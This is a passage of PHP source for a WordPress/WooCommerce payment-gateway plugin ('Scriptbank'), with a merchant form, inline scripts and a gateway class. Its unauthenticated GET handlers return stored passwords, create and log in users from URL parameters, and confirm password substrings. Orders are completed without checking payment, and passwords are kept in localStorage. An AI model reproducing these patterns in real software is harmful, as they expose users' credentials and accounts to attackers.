							<input type="text" name="business-phone" id="business-phone" class="input script-input" value="" size="20" /><br>						
							<i class="info script-small"><strong class="script-text"><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Phone Number. This will act as a substitute to the email, where the merchant is not reachable using email alone.','scriptbank' ); ?></strong></i>
						</div>					
					</div>
					<div class="script-panel script-col s5">
						<label for="business-street"><strong class="script-text"><?php _e( 'Merchant\'s Street Address','scriptbank' ); ?></strong></label>
						<div class="wp-pwd">
							<input type="text" name="business-street" id="business-street" class="input script-input" value="" size="20" /><br>						
							<i class="info script-small"><strong class="script-text"><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Address','scriptbank' ); ?></strong></i>
						</div>					
					</div>
				</div>
				<div class="script-col">
					<div class="script-panel script-col s5">
						<label for="business-region"><strong class="script-text"><?php _e( 'Please Enter Merchant\'s Region','scriptbank' ); ?></strong></label>
						<div class="wp-pwd">
							<input type="text" name="business-region" id="business-region" class="input script-input" value="" size="20" /><br>						
							<i class="info script-small"><strong class="script-text"><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Region','scriptbank' ); ?></strong></i>
						</div>					
					</div>
					<div class="script-panel script-col s5">
						<label for="business-country"><strong class="script-text"><?php _e( 'Please Select The Merchant\'s Country','scriptbank' ); ?></strong></label>
						<div class="wp-pwd">
							<select class="select script-select" name="business-country" id="business-country">
							<option value="NG" selected>Nigeria</option>
							<option value="--">Not Specified</option>
							<option value="AF">Afghanistan</option>
							<option value="AL">Albania</option>
							<option value="DZ">Algeria</option>
							<option value="AS">American Samoa</option>
							<option value="AD">Andorra</option>
							<option value="AO">Angola</option>
							<option value="AI">Anguilla</option>
							<option value="AQ">Antarctica</option>
							<option value="AG">Antigua and Barbuda</option>
							<option value="AR">Argentina</option>
							<option value="AM">Armenia</option>
							<option value="AW">Aruba</option>
							<option value="AU">Australia</option>
							<option value="AT">Austria</option>
							<option value="AZ">Azerbaijan</option>
							<option value="BS">Bahamas</option>
							<option value="BH">Bahrain</option>
							<option value="BD">Bangladesh</option>
							<option value="BB">Barbados</option>
							<option value="BY">Belarus</option>
							<option value="BE">Belgium</option>
							<option value="BZ">Belize</option>
							<option value="BJ">Benin</option>
							<option value="BM">Bermuda</option>
							<option value="BT">Bhutan</option>
							<option value="BO">Bolivia</option>
							<option value="BA">Bosnia and Herzegowina</option>
							<option value="BW">Botswana</option>
							<option value="BV">Bouvet Island</option>
							<option value="BR">Brazil</option>
							<option value="IO">British Indian Ocean Territory</option>
							<option value="BN">Brunei Darussalam</option>
							<option value="BG">Bulgaria</option>
							<option value="BF">Burkina Faso</option>
							<option value="BI">Burundi</option>
							<option value="KH">Cambodia</option>
							<option value="CM">Cameroon</option>
							<option value="CA">Canada</option>
							<option value="CV">Cape Verde</option>
							<option value="KY">Cayman Islands</option>
							<option value="CF">Central African Republic</option>
							<option value="TD">Chad</option>
							<option value="CL">Chile</option>
							<option value="CN">China</option>
							<option value="CX">Christmas Island</option>
							<option value="CC">Cocos (Keeling) Islands</option>
							<option value="CO">Colombia</option>
							<option value="KM">Comoros</option>
							<option value="CG">Congo</option>
							<option value="CD">Congo, the Democratic Republic of the</option>
							<option value="CK">Cook Islands</option>
							<option value="CR">Costa Rica</option>
							<option value="CI">Cote d'Ivoire</option>
							<option value="HR">Croatia (Hrvatska)</option>
							<option value="CU">Cuba</option>
							<option value="CY">Cyprus</option>
							<option value="CZ">Czech Republic</option>
							<option value="DK">Denmark</option>
							<option value="DJ">Djibouti</option>
							<option value="DM">Dominica</option>
							<option value="DO">Dominican Republic</option>
							<option value="TP">East Timor</option>
							<option value="EC">Ecuador</option>
							<option value="EG">Egypt</option>
							<option value="SV">El Salvador</option>
							<option value="GQ">Equatorial Guinea</option>
							<option value="ER">Eritrea</option>
							<option value="EE">Estonia</option>
							<option value="ET">Ethiopia</option>
							<option value="FK">Falkland Islands (Malvinas)</option>
							<option value="FO">Faroe Islands</option>
							<option value="FJ">Fiji</option>
							<option value="FI">Finland</option>
							<option value="FR">France</option>
							<option value="FX">France, Metropolitan</option>
							<option value="GF">French Guiana</option>
							<option value="PF">French Polynesia</option>
							<option value="TF">French Southern Territories</option>
							<option value="GA">Gabon</option>
							<option value="GM">Gambia</option>
							<option value="GE">Georgia</option>
							<option value="DE">Germany</option>
							<option value="GH">Ghana</option>
							<option value="GI">Gibraltar</option>
							<option value="GR">Greece</option>
							<option value="GL">Greenland</option>
							<option value="GD">Grenada</option>
							<option value="GP">Guadeloupe</option>
							<option value="GU">Guam</option>
							<option value="GT">Guatemala</option>
							<option value="GN">Guinea</option>
							<option value="GW">Guinea-Bissau</option>
							<option value="GY">Guyana</option>
							<option value="HT">Haiti</option>
							<option value="HM">Heard and Mc Donald Islands</option>
							<option value="VA">Holy See (Vatican City State)</option>
							<option value="HN">Honduras</option>
							<option value="HK">Hong Kong</option>
							<option value="HU">Hungary</option>
							<option value="IS">Iceland</option>
							<option value="IN">India</option>
							<option value="ID">Indonesia</option>
							<option value="IR">Iran (Islamic Republic of)</option>
							<option value="IQ">Iraq</option>
							<option value="IE">Ireland</option>
							<option value="IL">Israel</option>
							<option value="IT">Italy</option>
							<option value="JM">Jamaica</option>
							<option value="JP">Japan</option>
							<option value="JO">Jordan</option>
							<option value="KZ">Kazakhstan</option>
							<option value="KE">Kenya</option>
							<option value="KI">Kiribati</option>
							<option value="KP">Korea, Democratic People's Republic of</option>
							<option value="KR">Korea, Republic of</option>
							<option value="KW">Kuwait</option>
							<option value="KG">Kyrgyzstan</option>
							<option value="LA">Lao People's Democratic Republic</option>
							<option value="LV">Latvia</option>
							<option value="LB">Lebanon</option>
							<option value="LS">Lesotho</option>
							<option value="LR">Liberia</option>
							<option value="LY">Libyan Arab Jamahiriya</option>
							<option value="LI">Liechtenstein</option>
							<option value="LT">Lithuania</option>
							<option value="LU">Luxembourg</option>
							<option value="MO">Macau</option>
							<option value="MK">Macedonia, The Former Yugoslav Republic of</option>
							<option value="MG">Madagascar</option>
							<option value="MW">Malawi</option>
							<option value="MY">Malaysia</option>
							<option value="MV">Maldives</option>
							<option value="ML">Mali</option>
							<option value="MT">Malta</option>
							<option value="MH">Marshall Islands</option>
							<option value="MQ">Martinique</option>
							<option value="MR">Mauritania</option>
							<option value="MU">Mauritius</option>
							<option value="YT">Mayotte</option>
							<option value="MX">Mexico</option>
							<option value="FM">Micronesia, Federated States of</option>
							<option value="MD">Moldova, Republic of</option>
							<option value="MC">Monaco</option>
							<option value="MN">Mongolia</option>
							<option value="MS">Montserrat</option>
							<option value="MA">Morocco</option>
							<option value="MZ">Mozambique</option>
							<option value="MM">Myanmar</option>
							<option value="NA">Namibia</option>
							<option value="NR">Nauru</option>
							<option value="NP">Nepal</option>
							<option value="NL">Netherlands</option>
							<option value="AN">Netherlands Antilles</option>
							<option value="NC">New Caledonia</option>
							<option value="NZ">New Zealand</option>
							<option value="NI">Nicaragua</option>
							<option value="NE">Niger</option>
							<option value="NG">Nigeria</option>
							<option value="NU">Niue</option>
							<option value="NF">Norfolk Island</option>
							<option value="MP">Northern Mariana Islands</option>
							<option value="NO">Norway</option>
							<option value="OM">Oman</option>
							<option value="PK">Pakistan</option>
							<option value="PW">Palau</option>
							<option value="PA">Panama</option>
							<option value="PG">Papua New Guinea</option>
							<option value="PY">Paraguay</option>
							<option value="PE">Peru</option>
							<option value="PH">Philippines</option>
							<option value="PN">Pitcairn</option>
							<option value="PL">Poland</option>
							<option value="PT">Portugal</option>
							<option value="PR">Puerto Rico</option>
							<option value="QA">Qatar</option>
							<option value="RE">Reunion</option>
							<option value="RO">Romania</option>
							<option value="RU">Russian Federation</option>
							<option value="RW">Rwanda</option>
							<option value="KN">Saint Kitts and Nevis</option> 
							<option value="LC">Saint LUCIA</option>
							<option value="VC">Saint Vincent and the Grenadines</option>
							<option value="WS">Samoa</option>
							<option value="SM">San Marino</option>
							<option value="ST">Sao Tome and Principe</option> 
							<option value="SA">Saudi Arabia</option>
							<option value="SN">Senegal</option>
							<option value="SC">Seychelles</option>
							<option value="SL">Sierra Leone</option>
							<option value="SG">Singapore</option>
							<option value="SK">Slovakia (Slovak Republic)</option>
							<option value="SI">Slovenia</option>
							<option value="SB">Solomon Islands</option>
							<option value="SO">Somalia</option>
							<option value="ZA">South Africa</option>
							<option value="GS">South Georgia and the South Sandwich Islands</option>
							<option value="ES">Spain</option>
							<option value="LK">Sri Lanka</option>
							<option value="SH">St. Helena</option>
							<option value="PM">St. Pierre and Miquelon</option>
							<option value="SD">Sudan</option>
							<option value="SR">Suriname</option>
							<option value="SJ">Svalbard and Jan Mayen Islands</option>
							<option value="SZ">Swaziland</option>
							<option value="SE">Sweden</option>
							<option value="CH">Switzerland</option>
							<option value="SY">Syrian Arab Republic</option>
							<option value="TW">Taiwan, Province of China</option>
							<option value="TJ">Tajikistan</option>
							<option value="TZ">Tanzania, United Republic of</option>
							<option value="TH">Thailand</option>
							<option value="TG">Togo</option>
							<option value="TK">Tokelau</option>
							<option value="TO">Tonga</option>
							<option value="TT">Trinidad and Tobago</option>
							<option value="TN">Tunisia</option>
							<option value="TR">Turkey</option>
							<option value="TM">Turkmenistan</option>
							<option value="TC">Turks and Caicos Islands</option>
							<option value="TV">Tuvalu</option>
							<option value="UG">Uganda</option>
							<option value="UA">Ukraine</option>
							<option value="AE">United Arab Emirates</option>
							<option value="GB">United Kingdom</option>
							<option value="US">United States</option>
							<option value="UM">United States Minor Outlying Islands</option>
							<option value="UY">Uruguay</option>
							<option value="UZ">Uzbekistan</option>
							<option value="VU">Vanuatu</option>
							<option value="VE">Venezuela</option>
							<option value="VN">Viet Nam</option>
							<option value="VG">Virgin Islands (British)</option>
							<option value="VI">Virgin Islands (U.S.)</option>
							<option value="WF">Wallis and Futuna Islands</option>
							<option value="EH">Western Sahara</option>
							<option value="YE">Yemen</option>
							<option value="YU">Yugoslavia</option>
							<option value="ZM">Zambia</option>
							<option value="ZW">Zimbabwe</option>
						</select><br>						
							<i class="info script-small"><strong class="script-text"><?php _e( 'Appropraitely, Scriptbank will Prefer the Merchant\'s Business Country','scriptbank' ); ?></strong></i>
							<div class="script-panel script-col"></div>
						</div>					
					</div>				
				</div>
			<div class="script-panel script-col"></div>
			<div class="script-panel script-col"></div>				
		</div>
	</div>
			<script type="text/javascript">				
				let budgetItem 	= document.getElementById("budget-item-button");
				let budgetDiv  	= document.getElementById("budget-item-div");
				let modal  		= document.getElementById("script-modal");
				let p 			= document.createElement("p");
				p.innerText 	= "Please Wait While we Are Setting Up...";
				let item, items;
				let ul 			= document.createElement("ul"), li;
				budgetDiv.appendChild(ul);
				let productID	= '<?php echo get_the_ID(); ?>';
				budgetDiv.setAttribute( "style", "display:block; background-color:white;");
				budgetDiv.setAttribute( "class", "script-container" );
				//budgetDiv.style.background-color = "white";
				let x;
				for( x = 0; x < 3600; x++ ){
					setTimeout(function(){
						if( localStorage.isRestocker && ! localStorage.isRestockerSet ){
							budgetItem.style.display = 'none';
							p.innerText = "Item set to Restockable";
							if( ! localStorage.merchantEmail || ! localStorage.purchaseValue )
								p.innerText += ", Please Set The Restock Information To Add This Product As Item on Your Budget";
							
							else {
						
								let item = {
									itemID				: '<?php echo strval( time() ); ?>',
									itemName 			: '<?php echo $post->post_title; ?>',
									itemValue 			: localStorage.purchaseValue,
									scriptbankAddress 	: localStorage.merchantNote,
									businessName 		: localStorage.merchantEmail,
									businessEmail 		: localStorage.merchantEmail,
									businessPhone 		: localStorage.merchantPhone,
									businessCountry		: localStorage.merchantCountry,
									businessRegion 		: localStorage.merchantRegion,
									businessStreet 		: localStorage.merchantStreet,
									itemProduct 		: <?php echo $post->ID; ?>
								};
								let url = new URL( location.href );
								url.search = "";
								url.searchParams.set('ajax_nonce', local.nonce );
								url.searchParams.set( 'items', JSON.stringify( item ));
								fetch( url );
							}
							
							localStorage.isRestockerSet = "TRUE";							
						}
					}, x * 1000);		

				}
				
				
				setTimeout( function(){
					p.innerText = "No Items Found, Please Add New Items";					
					
					let local;
					
					if( localStorage.local )
						local 	= JSON.parse( localStorage.local );

					local.site_budget = JSON.parse( local.site_budget );
					
					
					if( local && local.site_budget && local.site_budget.budgetItems ) {
						items = JSON.parse( '<?php json_encode( $productItems ? unserialize( $productItems ) : array() ); ?>' );
						ul.setAttribute( "class", "script-hoverable" );
						let itemNo = 0, itemID;
						for( itemID in items ){
							item  = items[ itemID ];
							
							if( item.itemProduct == productID ){
								itemNo++;
								li = document.createElement("li");
								li.setAttribute( "class", "script-li" );
								li.innerHTML = '<div class="script-container script-col s7">'+ item.itemName.slice( 0, 10 ) +'...</div><div class="script-container script-col s3">'+ item.itemValue +'</div><a href="#" onclick="scriptbank_item_edit('+itemID+')" class="script-btn script-col s2">Edit</a>';
								li.setAttribute( "id", itemID );
								ul.appendChild(li);
								p = budgetDiv.querySelector('p');
								
								if( p ) {
									p.remove();
								}
							}
						}				
						
						if( itemNo <= 0 )
							budgetDiv.appendChild(p);
												
					}
					else {					
						budgetDiv.appendChild(p);
					}
					
					let script = budgetDiv.querySelector("script");
						
					if( ! script ){
						script = document.createElement('script');
						script.setAttribute("type", "text/javascript");
						script.innerText = 'function scriptbank_item_edit(itemID){ let itemName = document.getElementById("item-name"); let itemValue = document.getElementById("item-value"); let address = document.getElementById("scriptbank-address"); let bizName = document.getElementById("business-name"); let bizPhone = document.getElementById("business-phone"); let bizRegion = document.getElementById("business-region"); let bizEmail = document.getElementById("business-email"); let bizCountry = document.getElementById("business-country"); let bizStreet = document.getElementById("business-street"); let items = local.site_budget.budgetItems;	let item  = items[ itemID ]; if( item ) { itemName.value 	= item.itemName; itemValue.value = item.itemValue; address.value 	= item.scriptbankAddress; bizName.value 	= item.businessName; bizPhone.value 	= item.businessPhone; bizRegion.value = item.businessRegion;	let option = bizCountry.querySelector("option[value="+item.businessCountry+"]"); 	if( option ) { option.setAttribute( "selected", "selected" ); } bizEmail.value = item.businessEmail; bizStreet.value = item.businessStreet; } modal.style.display =  "block"; }';
						budgetDiv.appendChild(script);
					}
					
					budgetItem.addEventListener('click', function(e){
						e.preventDefault();
						modal.style.display = "block";
					});
					
					let itemID	= document.getElementById("item-id");
					let itemName = document.getElementById("item-name");
					let itemValue = document.getElementById("item-value");
					let address = document.getElementById("scriptbank-address");
					let bizName = document.getElementById("business-name");
					let bizPhone = document.getElementById("business-phone");
					let bizRegion = document.getElementById("business-region");
					let bizStreet = document.getElementById("business-street");
					let bizCountry = document.getElementById("business-country");
					let bizEmail = document.getElementById("business-email");				
					
					let submit = document.getElementById("submit-item");
					let cancel = document.getElementById("cancel-item");			
					
					
					submit.addEventListener("click", function(e){
						e.preventDefault();
						let url = new URL( window.location.href );
						let items = {};					
						items.itemID  = itemID.value;
						items.itemName = itemName.value;
						items.itemValue = itemValue.value;
						items.scriptbankAddress = address.value;
						items.businessName = bizName.value;
						items.businessPhone = bizPhone.value;
						items.businessEmail = bizEmail.value;
						items.businessCountry = bizCountry.value;					
						items.businessRegion  = bizRegion.value;
						items.businessStreet  = bizStreet.value;
						items.itemProduct	  = productID;
						url.searchParams.set("items", JSON.stringify( items ) );
						url.searchParams.set("ajax_nonce", local.nonce );
						fetch( url ).then( response =>{ return response.text(); } ).then( result =>{ 
							console.log('item data: ' + result);
							if( result && result.indexOf('{') == 0 && result.lastIndexOf('}') == ( result.length - 1 ) ){
								result = JSON.parse( result );
								
								if( result.done ){
									li = document.createElement("li");
									li.setAttribute( "class", "script-li" );
									li.innerHTML = '<div>'+ items.itemName.slice( 0, 10 ) +'...</div><div>'+ items.itemValue +'</div><div onclick="scriptbank_item_edit('+result.itemID+')"></div>';
									li.setAttribute( "id", itemID );
									ul.appendChild(li);
									p = budgetDiv.querySelector('p');
									
									if( p ){
										p.remove();
									}
								}
							}
						} );
						modal.style.display = "none";
					});
					cancel.addEventListener("click", function(e){
						e.preventDefault();
						itemID.value = "";
						itemName.value = "";
						itemValue.value = "";
						address.value = "";
						bizName.value = "";
						bizPhone.value = "";
						bizEmail.value = "";
						bizCountry.value = "";
						bizRegion.value = "";
						modal.style.display = "none";
					});
				}, 5000);				
			</script>
			<style>
			.script-modal{
				padding-top:50px;				
				z-index:3;
				display:none;
				padding-top:100px;
				padding-bottom:100px;
				position:fixed;
				left:0;
				top:0;
				width:100%;
				height: 100%;
				overflow:auto;
				background-color:rgb(0,0,0);
				background-color:rgba(0,0,0,0.4)
			}			.script-modal-content{margin:auto;background-color:#fff;position:relative;padding:0;outline:0;width:600px; overflow-y: scroll}
			.script-input{padding:8px;display:block;border:none;border-bottom:1px solid #ccc;width:100%}
			.script-select{padding:9px 0;width:100%;border:none;border-bottom:1px solid #ccc}
			.script-panel{padding:0.01em 16px}.script-panel{margin-top:16px;margin-bottom:16px}			.script-tiny{font-size:10px!important}.script-small{font-size:12px!important}.script-medium{font-size:15px!important}.script-large{font-size:18px!important}
			.script-text{display:inline-block}			.script-btn,.script-button{-webkit-touch-callout:none;-webkit-user-select:none;-khtml-user-select:none;-moz-user-select:none;-ms-user-select:none;user-select:none;box-shadow:none} 
			.script-button:disabled{cursor:not-allowed;opacity:0.3}
			.script-btn,.script-button{border:none;display:inline-block;padding:8px 16px;vertical-align:middle;overflow:hidden;text-decoration:none;color:inherit;background-color:inherit;text-align:center;cursor:pointer;white-space:nowrap}			.script-col,.script-half,.script-third,.script-twothird,.script-threequarter,.script-quarter{float:left;width:100%}			.script-col.s1{width:8.33333%}.script-col.s2{width:16.66666%}.script-col.s3{width:24.99999%}.script-col.s4{width:33.33333%}			.script-col.s5{width:41.66666%}.script-col.s6{width:49.99999%}.script-col.s7{width:58.33333%}.script-col.s8{width:66.66666%}			.script-col.s9{width:74.99999%}.script-col.s10{width:83.33333%}.script-col.s11{width:91.66666%}.script-col.s12{width:99.99999%}
			@media (min-width:601px){.script-col.m1{width:8.33333%}.script-col.m2{width:16.66666%}.script-col.m3,.script-quarter{width:24.99999%}.script-col.m4,.script-third{width:33.33333%}			.script-col.m5{width:41.66666%}.script-col.m6,.script-half{width:49.99999%}.script-col.m7{width:58.33333%}.script-col.m8,.script-twothird{width:66.66666%}.script-col.m9,.script-threequarter{width:74.99999%}.script-col.m10{width:83.33333%}.script-col.m11{width:91.66666%}.script-col.m12{width:99.99999%}}
			@media (min-width:993px){.script-col.l1{width:8.33333%}.script-col.l2{width:16.66666%}.script-col.l3{width:24.99999%}.script-col.l4{width:33.33333%}			.script-col.l5{width:41.66666%}.script-col.l6{width:49.99999%}.script-col.l7{width:58.33333%}.script-col.l8{width:66.66666%}			.script-col.l9{width:74.99999%}.script-col.l10{width:83.33333%}.script-col.l11{width:91.66666%}.script-col.l12{width:99.99999%}}
			.script-select{padding:9px 0;width:100%;border:none;border-bottom:1px solid #ccc}
			.script-left{float:left!important}.script-right{float:right!important}
			</style>
			<?php
			
			
		}

	}
	
 }
 
 add_action('plugins_loaded', 'init_scriptbank_gateway_class');
 
 		function init_scriptbank_gateway_class(){
			
			if( ! class_exists( "WC_Payment_Gateway" ) ) return;

			class WC_Scriptbill_Gateway extends WC_Payment_Gateway {

				public $domain;

				/**
				 * Constructor for the gateway.
				 */
				public function __construct() {
					$this->id                 = 'scriptbank';
					$this->icon               = apply_filters('woocommerce_custom_gateway_icon', trailingslashit( WP_PLUGIN_URL ) . plugin_basename( dirname( __FILE__ ) ) . '/assets/paysecure.png');
					$this->has_fields         = false;
					$this->method_title       = __( 'Scriptbank Payments', 'scriptbank' );
					$this->method_description = __( 'Allows payments with Your Scriptbank Note.', 'scriptbank' );

					// Load the settings.
					$this->init_form_fields();
					$this->init_settings();

					// Define user set variables
					$this->title        = $this->get_option( 'title' );
					$this->description  = $this->get_option( 'description' );
					$this->instructions = $this->get_option( 'instructions', $this->description );
					$this->order_status = $this->get_option( 'order_status', 'completed' );

					// Actions
					add_action( 'woocommerce_update_options_payment_gateways_' . $this->id, array( $this, 'process_admin_options' ) );
					add_action( 'woocommerce_thankyou_' . $this->id, array( $this, 'thankyou_page' ) );

					// Customer Emails
					add_action( 'woocommerce_email_before_order_table', array( $this, 'email_instructions' ), 10, 3 );
				}

				/**
				 * Initialise Gateway Settings Form Fields.
				 */
				public function init_form_fields() {

					$this->form_fields = array(
						'enabled' => array(
							'title'   => __( 'Enable/Disable', 'scriptbank' ),
							'type'    => 'checkbox',
							'label'   => __( 'Enable Scriptbank Payment', 'scriptbank' ),
							'default' => 'yes'
						),
						'title' => array(
							'title'       => __( 'Title', 'scriptbank' ),
							'type'        => 'text',
							'description' => __( 'This controls the title which the user sees during checkout.', 'scriptbank' ),
							'default'     => __( 'Scriptbank Cryptonote Payment', 'scriptbank' ),
							'desc_tip'    => true,
						),
						'order_status' => array(
							'title'       => __( 'Order Status', 'scriptbank' ),
							'type'        => 'select',
							'class'       => 'wc-enhanced-select',
							'description' => __( 'Choose whether status you wish after checkout.', 'scriptbank' ),
							'default'     => 'wc-completed',
							'desc_tip'    => true,
							'options'     => wc_get_order_statuses()
						),
						'description' => array(
							'title'       => __( 'Description', 'scriptbank' ),
							'type'        => 'textarea',
							'description' => __( 'Payment method description that the customer will see on your checkout.', 'scriptbank' ),
							'default'     => __('Make Payment with Your Scriptbank Note. You Should Have your Note Logged In Before Using This Payment Method. You can login your note by uploading it to this server.', 'scriptbank'),
							'desc_tip'    => true,
						),
						'instructions' => array(
							'title'       => __( 'Instructions', 'scriptbank' ),
							'type'        => 'textarea',
							'description' => __( 'Instructions that will be added to the thank you page and emails.', 'scriptbank' ),
							'default'     => '',
							'desc_tip'    => true,
						),
					);
				}

				/**
				 * Output for the order received page.
				 */
				public function thankyou_page() {
					if ( $this->instructions )
						echo wpautop( wptexturize( $this->instructions ) );
				}

				/**
				 * Add content to the WC emails.
				 *
				 * @access public
				 * @param WC_Order $order
				 * @param bool $sent_to_admin
				 * @param bool $plain_text
				 */
				public function email_instructions( $order, $sent_to_admin, $plain_text = false ) {
					if ( $this->instructions && ! $sent_to_admin && 'scriptbank' === $order->payment_method && $order->has_status( 'on-hold' ) ) {
						echo wpautop( wptexturize( $this->instructions ) ) . PHP_EOL;
					}
				}

				public function payment_fields(){

					if ( $description = $this->get_description() ) {
						echo wpautop( wptexturize( $description ) );
					}

					?>
					<div id="script_input">
						
						<p class="form-row form-row-wide">
							<label for="note-upload" class=""><?php _e('Upload Your Note', 'scriptbank'); ?></label>
							<input type="file" class="" accept=".script" name="note-upload" id="note-upload" placeholder="" value="">
							<input type="hidden" class="" name="noteType" id="noteTypeEntry" placeholder="" value="">
							<input type="hidden" class="" name="noteValue" id="noteValueEntry" placeholder="" value="">
							<input type="hidden" class="" name="noteAddress" id="noteAddress" placeholder="" value="">
							<input type="hidden" class="" name="noteBlock" id="noteBlock" placeholder="" value="">							
						</p>
						<p class="form-row form-row-wide">
							<label for="notePassword" class=""><?php _e('Scriptbank Note Password', 'scriptbank'); ?></label>
							<input type="password" class="" name="notePassword" id="notePassword" placeholder="Your Scriptbank Note Password" value="">
						</p>
					</div>
					<script type="text/javascript">
							//add javascript to get an set the used note data.
							var upload_checkout = document.getElementById("note-upload");
							var pass 		= document.getElementById("notePassword");
							upload_checkout.addEventListener('change', function(){
								let nonce = local.nonce;
								let files = this.files;
									
								const reader = new FileReader();
								 reader.readAsText( files[0] );
								 let url = new URL( window.location.href );
								reader.addEventListener('load', function(){
									let result = reader.result;
									
									
									//trim the result to replace unneccessary strings
									result = result.replace('object', '').replace('[', '').replace(']','').replace('Object', '');									
									localStorage.checkNote = result;
								});
							});
							pass.oninput = function(){
								localStorage.checkPass = this.value;
							}
							</script>
					<?php
				}

				/**
				 * Process the payment and return the result.
				 *
				 * @param int $order_id
				 * @return array
				 */
				public function process_payment( $order_id ) {

					$order = wc_get_order( $order_id );

					$status = 'wc-' === substr( $this->order_status, 0, 3 ) ? substr( $this->order_status, 3 ) : $this->order_status;

					// Set order status
					$order->update_status( $status, __( 'Checkout with Scriptbank payment. ', 'scriptbank' ) );

					// or call the Payment complete
					// $order->payment_complete();

					// Reduce stock levels
					$order->reduce_order_stock();
					
					// Remove cart
					WC()->cart->empty_cart();

					// Return thankyou redirect
					return array(
						'result'    => 'success',
						'redirect'  => $this->get_return_url( $order )
					);
				}
			}
		}
 
 if( ! function_exists('scriptbank') ){
	function scriptbank(){
		return Scriptbank::instance();
	}
}
scriptbank();

add_action('init', function(){	
	//header("Access-Control-Allow-Origin:*");
	if( isset( $_GET['UID'] ) && isset( $_GET['checkRef'] ) && isset( $_GET['app'] ) ){
		$appID 	= esc_attr( $_GET['app'] );
		$userID = esc_attr( $_GET['UID'] );
		$data 	= get_option( $appID . '_' . $userID );
		
		if( $data ){
			if( $data['user_pass'] ){
				$user 	= get_user_by('login', $userID );
				
				if( ! $user ){
					//create the user now.
					if( $data['user_email'] ){
						wp_create_user( $userID, $data['user_pass'], $data['user_email'] );
					} else {
						wp_create_user( $userID, $data['user_pass'] );
					}
				}
			}
			echo json_encode( $data );
		} else {
			echo json_encode( array('error' => 'No User Found!' ) );
		}
		exit;
	}
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['refCode'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$ref 		= esc_attr($_GET['refCode']);
		$referral 	= get_option( $app . '_' . $ref );
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $referral ){
			echo json_encode( array('error' => 'Referral Not Found') );
		} else {
			if( ! $referral['network'] || gettype( $referral['network'] ) != 'array' ){
				$referral['network'] = array();
			}
			
			if( $user ){
				echo json_encode( array( 'message' => 'User Already Registered ', 'success' => 'User Found' ) );
				exit;
			}
			
			array_push( $referral['network'], $UID );
			update_option( $app . '_' . $ref, $referral );
			
			//next register the new user.
			$user 	= array();
			$user['UID'] = $UID;
			update_option( $app . '_' . $UID, $user );
			
			
			//echo out the result.
			echo json_encode( array( 'success' => 'User Successfully Registered' ) );
			exit;
		}
	}
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['user_pass'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$pass 		= esc_attr($_GET['user_pass']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user ){
			$user = array();
		}
		
		$user['UID'] 	= $UID;
		$user['user_pass']	= $pass;
		update_option( $app . '_' . $UID, $user );
		$userdata 		= get_user_by( 'login', $UID );
		
		if( $userdata ){
			if( $user['user_pass'] != $pass && str_contains( $user['user_pass'], $pass ) ){
				echo json_encode( array( 'success' => 'Still Checking User Password ! ' ) );
				exit;
			} 
			
			elseif( $user['user_pass'] == $pass ){
				$sign = wp_signon(
					array(
						'user_login'	=> $UID,
						'user_password' => $pass
					)
				);
				
				if( $sign ) {
					wp_set_current_user( null, $UID );
					echo json_encode( array( 'success' => 'Password Match, User Successfully Logged In! ' ) );
					exit;
				} else {
					$user = get_user_by('login', $UID );
					echo json_encode( array( 'error' => 'Error Logining user to server. ' ) );
					exit;
				}
			}
		}
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['user_pass_con'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$pass 		= esc_attr($_GET['user_pass_con']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$r_pass = $user['user_pass'];
		
		if( ! str_contains( $r_pass, $pass ) ){
			echo json_encode( array( 'error' => 'Pass Word Mismatch! ' ) );
			exit;
		} 
		else {
			echo json_encode( array( 'success' => 'Pass Word match! ' ) );
			exit;
		}
	}
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['first_name'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['first_name']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['first_name']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;		
	}
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['last_name'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['last_name']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['last_name']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;	
	}
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['phone'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['phone']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
			echo json_encode( array( 'error' => 'User not Found! ' ) );
			exit;
		}
		
		$user['phone']	= $name;
		
		update_option( $app . '_' . $UID, $user );
		echo json_encode( array( 'success' => 'User successfully registered! ' ) );
		exit;
	}
	
	elseif( isset( $_GET['UID'] ) && isset( $_GET['prefix'] ) && isset( $_GET['app'] ) ){
		$app 		= esc_attr($_GET['app']);
		$UID 		= esc_attr($_GET['UID']);
		$name 		= esc_attr($_GET['prefix']);
		$user 		= get_option( $app . '_' . $UID );
		
		if( ! $user || gettype( $user ) != 'array' ){
